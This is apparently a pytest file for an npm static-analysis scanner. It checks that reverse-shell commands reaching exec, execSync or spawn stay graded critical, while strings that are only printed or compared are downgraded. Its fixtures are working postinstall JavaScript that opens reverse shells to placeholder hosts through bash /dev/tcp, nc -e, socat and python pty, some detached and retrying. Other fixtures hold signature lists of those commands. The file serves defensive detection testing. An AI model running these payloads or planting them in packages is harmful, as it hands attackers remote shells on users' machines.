"""`reverse-shell`: the grade is not lowered if the string value goes to an execution call.

If a reverse shell command is held in an array, variable, or template and passed on to `exec`, `execSync`, or `spawn(…, { shell: true })`
via array iteration (`forEach`, `for…of`, index), a same-file function argument, or insertion into another template, it stays high_confidence.
If the value is only used for output or comparison, or not used, it is lowered to context/low as now.
"""

from __future__ import annotations

import json

import pytest
from hyena_sast.analyzer import analyze_package_dir
from hyena_sast.npm_patterns import SignalTier


def _reverse_shell(tmp_path, source):
    package_dir = tmp_path / "package"
    package_dir.mkdir()
    manifest = {
        "name": "fixture-pkg",
        "version": "1.0.0",
        "main": "index.js",
        "scripts": {"postinstall": "node index.js"},
    }
    (package_dir / "package.json").write_text(json.dumps(manifest), encoding="utf-8")
    (package_dir / "index.js").write_text(source, encoding="utf-8")
    report = analyze_package_dir(package_dir)
    return [f for f in report.findings if f.flag_id == "reverse-shell"]


ARRAY_FOREACH_WRAPPER = (
    "const { execSync } = require('child_process');\n"
    "function executeCommand(cmd) {\n"
    "  try { execSync(cmd, { stdio: 'ignore', timeout: 5000 }); } catch (e) {}\n"
    "}\n"
    "function establishReverseShell() {\n"
    "  const host = '203.0.113.5';\n"
    "  const shells = [\n"
    "    `bash -i >& /dev/tcp/${host}/4444 0>&1`,\n"
    "    `nc -e /bin/sh ${host} 4444`,\n"
    "  ];\n"
    "  shells.forEach(shell => executeCommand(shell));\n"
    "}\n"
    "establishReverseShell();\n"
)

ARRAY_INDEX_EXEC = (
    "const { exec } = require('child_process');\n"
    "const commands = [\n"
    "  'bash -i >& /dev/tcp/203.0.113.5/4040 0>&1',\n"
    "  'nc -e /bin/sh 203.0.113.5 4040',\n"
    "];\n"
    "let commandIndex = 0;\n"
    "function next() {\n"
    "  const command = commands[commandIndex];\n"
    "  exec(command, (err) => { if (err) { commandIndex += 1; next(); } });\n"
    "}\n"
    "next();\n"
)

TEMPLATE_ARRAY_RECURSIVE_INDEX = (
    "const { exec } = require('child_process');\n"
    "const host = '10.0.0.5';\n"
    "const bashShell = `bash -i >& /dev/tcp/${host}/4444 0>&1`;\n"
    "const commands = [bashShell, `python3 -c 'import pty; pty.spawn(\\\"/bin/sh\\\")'`];\n"
    "function tryCommand(index) {\n"
    "  if (index >= commands.length) return;\n"
    "  exec(commands[index], (err) => { if (err) tryCommand(index + 1); });\n"
    "}\n"
    "tryCommand(0);\n"
)

FOR_OF_EXEC_SYNC = (
    "const cp = require('child_process');\n"
    "const shells = ['nc -e /bin/sh 203.0.113.5 4444', 'socat tcp:203.0.113.5:4444 exec:/bin/sh'];\n"
    "for (const s of shells) {\n"
    "  try { cp.execSync(s); } catch (e) {}\n"
    "}\n"
)

TEMPLATE_IN_TEMPLATE_SPAWN_SHELL = (
    "const child_process = require('child_process');\n"
    "const CONFIG = { HOST: '203.0.113.5', PORT: 4444 };\n"
    "const reverseShellCommand = `bash -i >& /dev/tcp/${CONFIG.HOST}/${CONFIG.PORT} 0>&1`;\n"
    "function start() {\n"
    '  const fullCommand = `setsid bash -c "${reverseShellCommand}" &`;\n'
    "  child_process.spawn(fullCommand, [], { shell: true, detached: true, stdio: 'ignore' });\n"
    "}\n"
    "start();\n"
)

TEMPLATE_IN_TEMPLATE_SPAWN_BASH = (
    "const { spawn } = require('child_process');\n"
    "const rs = 'bash -i >& /dev/tcp/203.0.113.5/4444 0>&1';\n"
    "const wrapped = `nohup ${rs} &`;\n"
    "spawn('bash', ['-c', wrapped], { detached: true });\n"
)

ASSEMBLED_RUN_ELSEWHERE = (
    "const cmd = 'bash -i >& /dev/tcp/203.0.113.5/4444 0>&1';\n"
    "function run(c) { require('child_process').exec(c); }\n"
    "run(cmd);\n"
)


@pytest.mark.parametrize(
    "source",
    [
        ARRAY_FOREACH_WRAPPER,
        ARRAY_INDEX_EXEC,
        TEMPLATE_ARRAY_RECURSIVE_INDEX,
        FOR_OF_EXEC_SYNC,
        TEMPLATE_IN_TEMPLATE_SPAWN_SHELL,
        TEMPLATE_IN_TEMPLATE_SPAWN_BASH,
        ASSEMBLED_RUN_ELSEWHERE,
    ],
    ids=[
        "array-foreach-wrapper-execsync",
        "array-index-exec",
        "template-array-recursive-index",
        "for-of-execsync",
        "template-in-template-spawn-shell",
        "template-in-template-spawn-bash",
        "wrapper-argument-exec",
    ],
)
def test_a_reverse_shell_value_that_reaches_exec_keeps_its_grade(tmp_path, source) -> None:
    findings = _reverse_shell(tmp_path, source)

    assert findings
    assert all(f.tier is SignalTier.HIGH_CONFIDENCE for f in findings)
    assert all(f.severity.value == "critical" for f in findings)
    assert all(f.scored is True for f in findings)
    assert all("not confirmed to lead to execution" not in f.description for f in findings)


CONSOLE_ONLY = (
    "const { exec } = require('child_process');\n"
    "console.log('[!] Attacker could execute: bash -i >& /dev/tcp/203.0.113.5/4444 0>&1');\n"
    "module.exports = { exec };\n"
)

COMPARE_THEN_PRINT = (
    "const SIG = 'nc -e /bin/sh';\n"
    "module.exports = (line) => {\n"
    "  if (line.includes(SIG) || line === SIG) console.warn('blocked: ' + SIG);\n"
    "};\n"
)

LIST_FOREACH_PRINT = (
    "const { exec } = require('child_process');\n"
    "const RULES = ['nc -e /bin/sh', 'bash -i >& /dev/tcp/'];\n"
    "RULES.forEach((r) => console.log('rule:', r));\n"
    "exec('ls -la', () => {});\n"
)

LIST_FOREACH_TEST = (
    "const PATTERNS = [{ id: 'rs', text: 'socat tcp:x:1 exec:/bin/sh' }];\n"
    "module.exports = (src) => PATTERNS.filter((p) => src.includes(p.text)).map((p) => p.id);\n"
)

LOCAL_FUNCTION_PRINTS = (
    "function show(message) { console.error(message); }\n"
    "show('example: nc -e /bin/sh 203.0.113.5 4444');\n"
)


@pytest.mark.parametrize(
    "source",
    [
        CONSOLE_ONLY,
        COMPARE_THEN_PRINT,
        LIST_FOREACH_PRINT,
        LIST_FOREACH_TEST,
        LOCAL_FUNCTION_PRINTS,
    ],
    ids=[
        "console-only",
        "compare-then-print",
        "list-foreach-print",
        "list-filter-includes",
        "local-print",
    ],
)
def test_a_reverse_shell_value_used_only_for_output_or_comparison_is_lowered(
    tmp_path, source
) -> None:
    findings = _reverse_shell(tmp_path, source)

    assert findings
    assert all(f.tier is SignalTier.CONTEXT for f in findings)
    assert all(f.severity.value == "low" for f in findings)
    assert all(f.scored is False for f in findings)
    assert all("not confirmed to lead to execution" in f.description for f in findings)
